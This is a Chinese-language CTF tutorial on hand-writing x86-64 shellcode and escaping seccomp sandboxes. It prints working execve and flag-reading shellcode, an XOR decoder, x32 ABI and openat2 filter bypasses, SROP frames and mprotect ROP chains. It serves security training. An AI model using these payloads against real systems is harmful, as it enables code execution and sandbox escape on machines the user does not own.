---
title: CTF Pwn - Shellcode 编写与 seccomp 沙箱绕过
categories:
  - pwn
topics:
  - shellcode
  - seccomp
  - BPF
  - ORW
  - openat2
  - x32 ABI
  - SROP
  - mprotect
  - JIT
signals:
  - seccomp-tools dump 有输出
  - execve 被禁用
  - 只允许 open/read/write
  - shellcode 长度受限
  - 字符集受限（无 null、字母数字）
  - NX 开启但可 mprotect/mmap
  - 自定义 JIT 或 VM
load_when: 题目启用 seccomp、只给一段可执行缓冲区，或要求手写 shellcode 并绕过 null/字符集/长度限制时使用。
---

# CTF Pwn - Shellcode 编写与 seccomp 沙箱绕过

> **适用版本**: Linux 5.6+（openat2）、glibc 2.27–2.42、pwntools 4.x、seccomp-tools
> **最后更新**: 2026-11-28
> **覆盖**: 位置无关 shellcode、编码与长度约束、seccomp-BPF 规则阅读、ORW/openat2/sendfile、x32 ABI、SROP、mprotect、JIT/VM
> **参考**: man7 seccomp/openat2/sendfile、pwntools docs、seccomp-tools、ctf-wiki

---

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [shellcode 的落点与位置无关](#shellcode-的落点与位置无关)
  - [编码、坏字符与长度](#编码坏字符与长度)
  - [seccomp BPF 规则阅读](#seccomp-bpf-规则阅读)
  - [ORW 与替代 syscall](#orw-与替代-syscall)
  - [x32 ABI 与 32 位 compat](#x32-abi-与-32-位-compat)
  - [SROP 与 mprotect](#srop-与-mprotect)
  - [JIT 与 VM 场景](#jit-与-vm-场景)
- [攻击链与解题流程](#攻击链与解题流程)

- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

先回答两个独立问题：**代码放哪、以什么权限执行**，以及 **filter 允许哪些 syscall**。只答对一个，exploit 都会在最后一步失败。

1. `checksec --file=./chall`；`readelf -lW ./chall | grep GNU_STACK` 看栈是否可执行；gdb 里 `vmmap` 找 `rwx` 页。
2. `seccomp-tools dump ./chall > sc.txt`；先看最后一行的默认动作，再找 `execve=59`、`open=2`、`openat=257`、`read=0`、`write=1`。
3. `strace -f -e trace=prctl,seccomp,execve,openat,read,write ./chall` 确认过滤器何时安装、哪种 syscall 触发 `SIGSYS`。
4. 记录载荷入口与限制：返回地址偏移、可写缓冲区地址、最大写入长度、坏字符集合、是否允许 `\n`。
5. 判断是否需要二次载荷：首段只有 ~20 字节时，先 `read` 一段更大的 stage 2。

| 观察 | 优先路线 |
| --- | --- |
| 栈可执行、无 seccomp | 直接跳 shellcode，先查坏字符 |
| 仅禁 `execve` | ORW：`open/read/write` |
| 禁 `open` | `openat(AT_FDCWD, ...)` → `openat2` |
| 禁 `read` | `pread64`、`readv`、`preadv2` |
| 禁 `write` | `writev`、`sendfile(1, fd, 0, n)` |
| 只允许 `write(1, ...)` | 仍可用 `sendfile`，其 `out_fd=1` |
| filter 只比 `nr == 59`、无 x32 guard | x32 ABI 或 `int 0x80` |
| 只有 `syscall; ret`，没有 pop 链 | SROP |
| `mprotect` 可用 | ROP 改页权限后跳 shellcode |
| `mprotect`/`mmap` 都禁 | 复用 JIT 的 RWX 页或打 monitor |
| 长度 < 30 字节 | stage 1 `read` loader |
| 只允许字母数字 | AE64 编码 + 解码 stub |

## 核心知识点

### shellcode 的落点与位置无关

shellcode 必须位置无关：入口地址由漏洞决定，代码里不能写死绝对地址。取字符串用 `push imm` 或 `lea rsi, [rip+label]`，取自身地址用 `call` + `pop`。不要假设寄存器初值，除 `rsp` 外都当脏数据。

```python
from pwn import *
context.arch = 'amd64'
sc = asm('''
    push 0x3b
    pop rax
    cdq
    mov rbx, 0x68732f2f6e69622f
    push rbx
    push rsp
    pop rdi
    xor esi, esi
    syscall
''')
assert len(sc) == 21 and b'\x00' not in sc
```

`cdq` 把 `edx` 清零（`rax=0x3b` 为正），省掉 `xor edx, edx`；`push rsp; pop rdi` 取得字符串地址。返回值不需要，`execve` 成功即换进程。这段 21 字节是长度下限，也可作为 mprotect 后的第二段。

### 编码、坏字符与长度

- **null-free**：优先用 `push imm8`、`xor`、`sub`、`cdq`，避免 `mov rax, imm64` 里出现 `\x00`。
- **badchars**：`encode(sc, avoid=b'\x00\x0a\x0d\x20')` 自动生成解码 stub；确认 `set(enc) & bad == set()`。
- **字母数字**：amd64 用 AE64；x86 可用 msfvenom 的 `x86/alpha_mixed`。解码器本身也要满足字符集，且通常依赖自修改，页必须可写。
- **长度**：21 字节是 execve 下限，ORW 约 40–60 字节；放不下就 stage 1，再 `read` 完整载荷。

```python
from pwn import *
context.arch = 'amd64'
key, raw = 0x42, asm(shellcraft.exit(0))
enc = bytes(b ^ key for b in raw)
sc = asm(f'''lea rsi, [rip + enc]
    mov ecx, {len(enc)}
    xor eax, eax
dec: xor byte ptr [rsi + rax], {key}
    inc eax
    cmp eax, ecx
    jl dec
    jmp rsi''') + enc
```

这是自修改 XOR 解码器：`enc` 必须位于可写页。若目标页是 RX，解码会 `SIGSEGV`，应把编码载荷放到 RW 缓冲区，解密后再 `mprotect` 或迁移过去。

短载荷的 stage 1（假设代码在栈上且栈可写）：

```asm
    sub rsp, 0x400
    xor eax, eax          /* read */
    xor edi, edi          /* fd 0 */
    mov rsi, rsp
    mov edx, 0x300
    syscall
    jmp rsp
```

`sub rsp` 把读缓冲区放到当前代码下方，避免 `read` 覆盖正在执行的 stage 1；若代码不在栈上，改用已知 `.bss` 地址。

### seccomp BPF 规则阅读

`seccomp-tools dump ./chall` 把内核里的 BPF 程序反汇编成 `line / CODE / JT / JF / K`。`JT/JF` 是相对**下一条指令**的跳转偏移，不是绝对行号。

| `seccomp_data` 字段 | 偏移 |
| --- | --- |
| `nr` | 0 |
| `arch` | 4 |
| `instruction_pointer` | 8 |
| `args[0..5]` | 16 + 8*i（低 32 位在 +0，高 32 位在 +4） |

`AUDIT_ARCH_X86_64 = 0xc000003e`，`AUDIT_ARCH_I386 = 0x40000003`。返回值：`0x7fff0000` ALLOW、`0x00000000` KILL_THREAD、`0x80000000` KILL_PROCESS、`0x00050000|errno` ERRNO、`0x00030000` TRAP。

```text
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x05 0xc000003e  if (A != ARCH_X86_64) goto 0007
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x02 0xffffffff  if (A != 0xffffffff) goto 0007
 0005: 0x15 0x01 0x00 0x0000003b  if (A == execve) goto 0007
 0006: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0007: 0x06 0x00 0x00 0x00000000  return KILL
```

读法：

- 0001 先校验架构；0003/0004 是 libseccomp 的 x32 guard：`nr >= 0x40000000` 且不等于 `-1` 就杀。缺少这两行时，`nr | 0x40000000` 能绕过 0005 的 `execve` 比较。
- 0005 是黑名单写法：命中 `execve` 跳 0007 杀，否则 0006 放行。白名单则相反，命中放行、末尾 KILL。
- BPF 只能看 syscall 号、arch、IP 和标量参数，**不能解引用指针**：`open("/flag")` 的路径无法被过滤，`write` 的 fd 可以。因此“只允许写 fd 1”的规则常可被 `sendfile(1, fd, 0, n)` 绕过。
- 返回 `ERRNO` 时 syscall 返回 `-errno` 而不是崩溃，程序可能继续跑；先看 shellcode 的返回值，别误判为没被拦。

### ORW 与替代 syscall

| 用途 | syscall | nr | 说明 |
| --- | --- | --- | --- |
| 打开 | `open` / `openat` / `openat2` | 2 / 257 / 437 | 逐级替代 |
| 读 | `read` / `pread64` / `readv` | 0 / 17 / 19 | `pread64` 可指定 offset |
| 写 | `write` / `writev` / `sendfile` | 1 / 20 / 40 | `sendfile` 最省内存 |
| 改权限 | `mprotect` / `mmap` | 10 / 9 | 页对齐、PROT=7 |
| 其他 | `execveat` / `rt_sigreturn` | 322 / 15 | 沙箱题常用 |

标准 ORW（把读缓冲区放在代码下方，避免自覆盖）：

```python
from pwn import *
context.arch = 'amd64'
sc = asm(shellcraft.open('/flag', 0))
sc += asm('''
    mov rdi, rax
    sub rsp, 0x200
    mov rsi, rsp
    mov edx, 0x100
    xor eax, eax
    syscall
''')
sc += asm('''
    mov edi, 1
    mov rsi, rsp
    mov edx, 0x100
    push 1
    pop rax
    syscall
''')
```

`openat2` 绕过禁 `open`/`openat`（Linux 5.6+，`struct open_how` 为 24 字节）：

```python
sc = asm('''
    mov eax, 437
    mov edi, -100
    lea rsi, [rip + path]
    sub rsp, 24
    mov qword ptr [rsp], 0
    mov qword ptr [rsp + 8], 0
    mov qword ptr [rsp + 16], 0
    mov rdx, rsp
    mov r10d, 24
    syscall
    mov edi, eax
    sub rsp, 0x100
    mov rsi, rsp
    mov edx, 0x100
    xor eax, eax
    syscall
    mov edi, 1
    mov rsi, rsp
    mov edx, 0x100
    push 1
    pop rax
    syscall
path: .asciz "/flag"
''')
```

`sendfile` 替代 read+write：`asm(shellcraft.sendfile(1, 'rax', 0, 0x100))`。`out_fd=1`，在 stdout 是 socket/pipe 时可用；返回 `EINVAL` 就退回 `writev`。`name_to_handle_at`/`open_by_handle_at`（303/304）需要 `CAP_DAC_READ_SEARCH`，容器内通常不可用，别当首选。

### x32 ABI 与 32 位 compat

x32 不是 32 位模式：进程仍是 64 位，`arch` 仍是 `AUDIT_ARCH_X86_64`，只是 syscall 号带 `__X32_SYSCALL_BIT = 0x40000000`，且指针参数按 32 位截断。

- dump 若只有 `A == 59` 而没有 `A >= 0x40000000` guard，`mov eax, 0x4000003b; syscall` 可执行 x32 `execve`；filter 看到的是 `0x4000003b`，不等于 59。
- 前提是内核启用 `CONFIG_X86_X32_ABI`，否则 `ENOSYS`；先查 `/boot/config-$(uname -r)`。
- 坑：x32 的路径指针必须低于 4GB。放在 `0x7fff...` 栈上会 `EFAULT`；改用非 PIE 的 `.bss` 或 `mmap(MAP_32BIT)`。

```python
sc = asm('''
    mov eax, 0x4000003b      /* x32 execve */
    lea rdi, [rip + binsh]   /* 地址必须低于 4GB */
    xor esi, esi
    xor edx, edx
    syscall
binsh: .asciz "/bin/sh"
''')
```

`int 0x80` 是另一种 compat 路径：从 64 位进程进入 32 位 syscall 表（`open=5`、`read=3`、`write=4`），`seccomp_data.arch` 变成 `AUDIT_ARCH_I386`，参数用 `ebx/ecx/edx`，指针同样截断到 32 位。只在 filter 没有对 i386 架构直接 KILL 时有效；`retf` 到 CS `0x23` 也受同样的低地址限制。

### SROP 与 mprotect

SROP 的触发是 `rax=15; syscall`，内核从 `rsp` 处的 `rt_sigframe` 恢复全部寄存器（含 `rip/rsp`）。它**不会**让被禁的 syscall 变合法：恢复后每条 `syscall` 仍会重新过 filter。它的价值是在只有 `syscall; ret`、没有 pop gadget 时一次性设置 `rax/rdi/rsi/rdx/r10/rip`。

```python
from pwn import *
context.arch = 'amd64'
frame_addr = 0x404800          # frame 字节实际所在地址，按题目替换
frame = SigreturnFrame()
frame.rax = constants.SYS_openat
frame.rdi = -100
frame.rsi = frame_addr + 0x300
frame.rdx = 0
frame.r10 = 0
frame.rip = syscall_ret
frame.rsp = frame_addr + len(frame)
payload = flat({off: p64(pop_rax_ret) + p64(15) + p64(syscall_ret) + bytes(frame)})
```

`len(frame)` 是 248。多帧链时，把下一帧放在 `frame_addr + 248`，并让当前帧的 `rsp` 指向它；`openat` 的返回值通常是 fd 3，后续 `read(3, ...)` 直接写死 3。若连 `pop rax` 都没有，可让 `read(0, buf, 15)` 的返回值 15 留在 `rax`，再 `syscall` 触发 sigreturn。

`mprotect(page, 0x1000, 7)` 把目标页改成 RWX，再跳 shellcode。用 pwntools：

```python
rop = ROP(elf)
rop.mprotect(page_addr & ~0xfff, 0x1000, 7)
rop.raw(shellcode_addr)
```

`page_addr` 必须页对齐，长度按页取整；没有 `mprotect` 符号时手写 `pop rdi/rsi/rdx + pop rax(10) + syscall`。若 `mprotect` 被禁而 `mmap` 可用，改 `mmap(0x10000, 0x1000, 7, 0x32, -1, 0)`（`MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED`），再把 shellcode `read` 到该地址；`memfd_create` + `mmap` 只在 filter 没按 `PROT_EXEC` 位拦截时才有意义。

### JIT 与 VM 场景

1. **JIT 缓冲区**：`mmap(PROT_READ|WRITE|EXEC)` 的页可直接放 shellcode；先 `grep rwx /proc/self/maps` 确认。若 JIT 编译后把页改成 RX，自修改解码器会崩，必须在写入阶段就放合法机器码。
2. **JIT spraying**：只能控制编译进代码的立即数时，把常量排成“从某偏移进入即可解码”的指令序列；入口偏移必须用 `disasm` 验证，不能靠猜。
3. **自定义 VM**：字节码不是机器码。先找解释器里暴露的 `syscall`/host call opcode；没有就利用 VM 的越界读写改解释器栈或函数表，回到 ROP，而不是硬塞 shellcode。
4. **用户态 monitor**：`ptrace` 或 `SECCOMP_RET_TRACE` 由父进程裁决，`seccomp-tools dump` 可能看不到完整策略；用 `strace -f` 看 `SIGSYS`/ptrace 停，转而攻击 monitor 进程或找它漏模拟的 syscall。

## 攻击链与解题流程

### Step 1：识别沙箱与载荷落点

```bash
checksec --file=./chall
seccomp-tools dump ./chall | tee sc.txt
strace -f -e trace=prctl,seccomp,execve,openat,read,write ./chall
readelf -lW ./chall | grep -E "GNU_STACK|LOAD"
```

把 dump 中出现的 syscall 与参数约束抄成表，标出 `execve/open/read/write` 是否可用；确认 `arch` 检查与 x32 guard。再看输入点：溢出偏移、可写地址、长度上限、坏字符。

### Step 2：决定执行权限的获取方式

按页面权限选路线：

| 条件 | 执行方式 |
| --- | --- |
| 已有 RWX 页 | 直接跳到载荷 |
| NX + 有 `mprotect` | ROP `mprotect(page, 0x1000, 7)` 后跳 |
| 只有 `syscall; ret` | SROP 设置 `rax=10` 或直接 ORW |
| `mprotect` 禁、`mmap` 可用 | `mmap` RWX 或 `MAP_FIXED` 已知地址 |
| 两者都禁 | 复用 JIT RWX 页或打 monitor |
| 载荷地址未知 | 优先 `.bss` / `MAP_FIXED`，别赌栈地址 |

### Step 3：写出最小可用原语

先只做 `open + read + write`（或 `open + sendfile`），不要一开始就拼完整 ROP。用 shellcraft 生成骨架，再手改寄存器与缓冲区；每加一条 syscall 都回到 dump 核对。完成后立刻量长度、查坏字符、`disasm` 看一遍。

### Step 4：按规则替换 syscall

| dump 限制 | 替换 |
| --- | --- |
| `open` 禁 | `openat(-100, path, 0)` |
| `openat` 也禁 | `openat2(437)`，`size=24` |
| `read` 禁 | `pread64(17)` / `readv(19)` |
| `write` 禁 | `sendfile(40)` / `writev(20)` |
| `execve` 禁 | ORW；若放 `execveat(322)` 可执行 fd |
| 只允许写 fd 1 | `sendfile(1, fd, 0, n)` |
| 只比 `nr`、无 x32 guard | x32 ABI / `int 0x80` |
| 允许 `rt_sigreturn` | SROP 替代 pop 链 |

### Step 5：本地验证与远程对齐

1. `make_elf(sc)` 起本地进程，确认不崩且有输出；`strace -f` 核对实际 syscall 号与 dump 一致。
2. 用题目 libc/ld 跑同一二进制；远程与本地 filter 可能不同（外层 wrapper 注入），本地 dump 为空时以 `strace` 的 `prctl` 为准。
3. 输出为空先查 fd：`write` 的 fd 是否为 1、`sendfile` 的 `out_fd` 是否为 1、`stdout` 是否被关闭。
4. 最后再对齐 libc 偏移与栈对齐；shellcode 本身不依赖 libc，但承载它的 ROP 链依赖。

## 常见变体与绕过

- **只禁 `execve`**：ORW 是默认答案；`open` 禁就换 `openat`，`openat` 禁再换 `openat2`。flag 路径先 `strings`/`ls` 确认，不要硬编码。
- **只禁 `open`**：`openat2(AT_FDCWD, path, &how, 24)`，`how = {0, 0, 0}`。`name_to_handle_at` 需要 `CAP_DAC_READ_SEARCH`，多数容器没有。
- **禁 `read`**：`pread64` 按 offset 读普通文件；`readv` 需要 iovec；`process_vm_readv` 只能读内存，不能读文件。
- **禁 `write`**：`sendfile(1, fd, 0, n)` 最稳，`out_fd=1` 常过 fd 白名单；`writev` 需要可写的 iovec。
- **禁 `execve` 但放 `execveat`**：`open("/bin/sh")` 后 `execveat(fd, "", argv, envp, AT_EMPTY_PATH)`；fd 与路径仍受参数过滤，先看 dump。
- **只比 `nr`、无 x32 guard**：x32 bit 绕过；内核不支持 x32 时退回 `int 0x80`，但要求缓冲低于 4GB。
- **`rt_sigreturn` 被允许**：SROP 替换 pop 链；若 filter 连 15 都杀，只能硬找 gadget。
- **`mprotect`/`mmap` 被禁**：复用 JIT 的 RWX 页；或打 `SECCOMP_RET_TRACE` 的 monitor 进程。
- **flag 已在内存**：不 open，直接 `write(1, addr, n)`；地址来自泄露或 `/proc/self/maps`。

## 工具与脚本模板

```bash
gem install seccomp-tools
seccomp-tools dump ./chall          # 反汇编当前进程安装的 filter
seccomp-tools disasm ./sc.bpf       # 反汇编已导出的 BPF
seccomp-tools --help                # emu/asm 等子命令
strace -f -e trace=prctl,seccomp ./chall
```

shellcode 校验脚本（改 `path` 后可直接跑）：

```python
import subprocess
from pwn import *
context.arch = 'amd64'
path = '/flag'                 # 本地无 flag 时改 /etc/hostname
sc = asm(
    shellcraft.open(path, 0) +
    'mov rdi, rax; sub rsp, 0x200; mov rsi, rsp; '
    'mov edx, 0x100; xor eax, eax; syscall' +
    'mov edi, 1; mov rsi, rsp; mov edx, 0x100; '
    'push 1; pop rax; syscall'
)
bad = set(b'\x00\x0a\x0d\x20')
assert not (set(sc) & bad), 'badchar in shellcode'
print(f'len={len(sc)} hex={sc.hex()}')
print(disasm(sc))
print(subprocess.run(['seccomp-tools', 'dump', './chall'],
                     capture_output=True, text=True).stdout)
p = process(make_elf(sc))
print(p.recvall(timeout=1))
```

`mprotect` + shellcode 的 ROP 骨架：

```python
rop = ROP(elf)
rop.mprotect(0x404000 & ~0xfff, 0x1000, 7)
rop.raw(sc_addr)               # sc 已通过 read 写入 .bss
io.sendline(flat({off: rop.chain()}))
```

无 `mprotect` 符号时，用 `pop rdi/rsi/rdx` 传参、`pop rax` 置 10、`syscall`；缺 gadget 就换 SROP 帧。

## 易错点与验证

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| `SIGSYS` / `Bad system call` | filter 返回 KILL | 换允许的 syscall，别重试原调用 |
| `open` 返回 `-EFAULT` | x32/int80 的指针高于 4GB | 把路径/缓冲放到低地址 |
| `sendfile` 返回 `-EINVAL` | `out_fd` 不是 socket/pipe | 改 `writev` 或 `write` |
| `mprotect` 返回 `-EINVAL` | 地址未页对齐或长度 0 | `addr & ~0xfff`，长度 0x1000 |
| 不崩但没输出 | fd 错、count 为 0、stdout 关闭 | `strace` 看返回值与 fd |
| 解码器 `SIGSEGV` | 目标页是 RX | 把编码载荷移到 RW 页 |
| 字母数字载荷跑飞 | 解码器入口偏移/寄存器初值错 | `disasm` 对齐，先本地跑 |
| SROP 循环或跑飞 | `rax` 不是 15、`frame.rsp` 不是下一帧 | 核对 `[pop rax, 15, syscall, frame]` |
| stage 1 崩溃 | `read` 覆盖了正在执行的代码 | `sub rsp` 或换 `.bss` |
| x32 返回 `ENOSYS` | 内核未开 `CONFIG_X86_X32_ABI` | 改 `int 0x80` 或 ORW |

验证顺序：长度/坏字符 → `disasm` → `make_elf` 本地执行 → `strace` 对照 dump → 同 libc、同 filter 远程。每一步保留 hex 与 strace 日志，便于区分是编码、权限还是规则问题。

## 进阶方向

- seccomp 内核侧：BPF verifier、`SECCOMP_FILTER_FLAG_TSYNC`、`SECCOMP_RET_USER_NOTIF` 与 `SECCOMP_RET_TRACE` 的 supervisor 模型。
- JIT/浏览器沙箱：W^X、JIT spraying 与 WASM sandbox；VM 逆向见 [knowledge/reverse-obfuscation-vm.md](reverse-obfuscation-vm.md)。
- 与栈/堆题组合：拿 ROP 后接 ORW 见 [knowledge/pwn-stack-rop.md](pwn-stack-rop.md)、[knowledge/pwn-heap-glibc.md](pwn-heap-glibc.md)；内核沙箱见 [knowledge/kernel-pwn.md](kernel-pwn.md)。
- 练习：pwn.college 的 sandbox 模块；自己写 C harness 安装不同 filter，再用 `seccomp-tools` 与 `strace` 对照。

## 参考来源

- [seccomp(2) — man7](https://man7.org/linux/man-pages/man2/seccomp.2.html) — 访问于 2026-11-28
- [openat2(2) — man7](https://man7.org/linux/man-pages/man2/openat2.2.html) — 访问于 2026-11-28
- [sendfile(2) — man7](https://man7.org/linux/man-pages/man2/sendfile.2.html) — 访问于 2026-11-28
- [mprotect(2) — man7](https://man7.org/linux/man-pages/man2/mprotect.2.html) — 访问于 2026-11-28
- [pwntools shellcraft.amd64](https://docs.pwntools.com/en/stable/shellcraft/amd64.html) — 访问于 2026-11-28
- [pwntools encoders](https://docs.pwntools.com/en/stable/encoders.html) — 访问于 2026-11-28
- [pwntools SROP](https://docs.pwntools.com/en/stable/rop/srop.html) — 访问于 2026-11-28
- [seccomp-tools](https://github.com/david942j/seccomp-tools) — 访问于 2026-11-28
- [seccomp filter 内核文档](https://docs.kernel.org/userspace-api/seccomp_filter.html) — 访问于 2026-11-28
- [ctf-wiki: C 沙盒逃逸](https://ctf-wiki.org/pwn/sandbox/seccomp/c-sandbox-escape/) — 访问于 2026-11-28
- [Guide-of-Seccomp-in-CTF](https://n132.github.io/2022/07/03/Guide-of-Seccomp-in-CTF.html) — 访问于 2026-11-28
- [AE64: amd64 alphanumeric encoder](https://github.com/veritas501/ae64) — 访问于 2026-11-28
